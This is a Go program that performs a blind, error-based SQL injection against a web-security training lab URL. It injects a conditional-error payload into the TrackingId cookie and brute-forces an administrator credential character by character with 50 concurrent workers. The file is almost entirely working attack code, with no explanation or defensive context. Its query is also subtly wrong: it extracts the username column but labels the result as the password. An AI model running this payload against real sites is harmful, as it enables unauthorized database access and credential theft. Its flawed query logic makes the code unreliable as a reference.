package main

import (
	"context"
	"fmt"
	"net/http"
	"sync"
)

const (
	TargetURL           = "https://0ab50099040ff2dad4d57a4a0023003a.web-security-academy.net/"
	ConditionalResponse = "Welcome back!"
	MaxWorkers          = 50
	passLen             = 20
	chars               = "abcdefghijklmnopqrstuvwxyz" + // a-z
		"ABCDEFGHIJKLMNOPQRSTUVWXYZ" + // A-Z
		"0123456789" // 0-9
	// "!@#$%^&*()-_=+[]{}|;:',.<>?/`~" +  // Symbols (optional)
	// " "
)

var Password []rune

var client = &http.Client{
	Timeout: 0,
}

func main() {
	Password = make([]rune, 20)
	fmt.Println("[*] Starting Attack...")

	// Iterate through password positions sequentially
	for i := 1; i <= passLen; i++ {
		found := bruteForcePosition(i)
		if !found {
			fmt.Printf("\n[!] Could not find character for position %d. Stopping.\n", i)
			break
		}
	}
	fmt.Println("\n[*] Done.")
	// Print final password (ignoring index 0)
	fmt.Printf("[*] Final Password: %s\n", string(Password))

}

func bruteForcePosition(pos int) bool {
	// Create a buffered channel big enough for all chars so we don't block
	jobs := make(chan rune, len(chars))

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	var wg sync.WaitGroup

	for _, ch := range chars {
		jobs <- ch
	}
	close(jobs)

	foundCh := make(chan rune, 1)

	fmt.Printf("\r[*] Brute forcing position %d...", pos)

	for w := 0; w < MaxWorkers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			worker(ctx, jobs, pos, foundCh, cancel)
		}()
	}

	wg.Wait()
	close(foundCh)

	if foundChar, ok := <-foundCh; ok {
		Password[pos-1] = foundChar
		fmt.Printf("[+] Position %d found: %c\n", pos, foundChar)
		return true
	}

	return false
}

func worker(ctx context.Context, jobs <-chan rune, pos int, foundCh chan<- rune, cancel context.CancelFunc) {
	for ch := range jobs {
		// Check if context was cancelled by another worker
		select {
		case <-ctx.Done():
			return
		default:
		}

		if attack(ctx, pos, ch) {
			// Found it!
			select {
			case foundCh <- ch: // Send result
				cancel() // Stop other workers
			default:
			}
			return
		}
	}
}

func attack(ctx context.Context, pos int, ch rune) bool {

	req, err := http.NewRequestWithContext(ctx, "GET", TargetURL, nil)
	if err != nil {
		return false
	}
	condition := fmt.Sprintf("SUBSTR((SELECT username from users where username=%%27administrator%%27),%d,1)=%%27%c%%27", pos, ch)
	
	exploitedCookie := fmt.Sprintf("%%27 or (select case when(%s) then 1/0 else 1 end from dual where rownum=1)=1 -- ", condition)

	cookie := fmt.Sprintf("TrackingId=0xPelamar%s", exploitedCookie)
	req.Header.Add("Cookie", cookie)

	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	if resp.StatusCode == 500 {
		return true
	}
	return false
}



